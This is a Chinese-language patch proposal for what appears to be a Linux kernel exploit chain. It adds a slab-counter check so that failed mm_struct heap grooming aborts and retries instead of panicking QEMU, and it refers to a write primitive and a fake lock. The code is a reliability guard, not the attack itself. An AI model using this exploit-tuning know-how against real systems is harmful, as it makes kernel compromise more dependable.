# 补丁建议：写之前先判定"目标页是否真的被丢弃"（QEMU 专用，避免 2/7 的 panic）

## 为什么

QEMU 里 groom 命中率 `r24–r32` 5/9（`r24–r30` 4/7）；失败的 2/7 会走 walk → 读垃圾 fake lock →
`NULL pointer dereference at 00000038` → 内核 panic → 每次失败要重启等待。
而 **QEMU 的 guest 里 `/sys/kernel/slab/mm_struct/` 可读**（`slab_sysfs()` 已经在用），
所以在**发起 walk 之前**就能判断丢弃是否发生：没有丢弃就干净返回/重试，不崩。

## 判据

在 `[reclaim] DIAG after target emptied (tight)` 之后、`gl_write()` 之前：

```c
long slabs_before = <spray 之前的 slabs>;      /* 已有变量 */
long slabs_after  = slab_sysfs("slabs");
if (slabs_after < 0 || slabs_before < 0) {
    /* 读不到计数（真机）→ 不做判定，保持原行为 */
} else if (slabs_after >= slabs_before) {
    printf("[groom] ABORT: target slab not discarded (slabs %ld -> %ld); "
           "skipping the walk instead of crashing\n", slabs_before, slabs_after);
    fflush(stdout);
    return <错误码>;   /* 让调用方整轮重来 */
}
```

## 收益

把 "2/7 崩 + 重启 + 重连" 变成 "2/7 干净退出 + 立刻重试整轮"，
对 A（还没跑通的 no-syms 链）和 B（也要用同一写原语）都是**每次失败省 10+ 分钟**。

## 注意

- 真机读不到 `slab_sysfs`（返回 -1）⇒ 自动退回原行为，不会影响真机纪律；
- 若判定"已丢弃"但 walk 仍崩（说明命中判据不足），可以再加一条：
  丢弃后 `partial` 应 +1~2，一起作为联合判据。
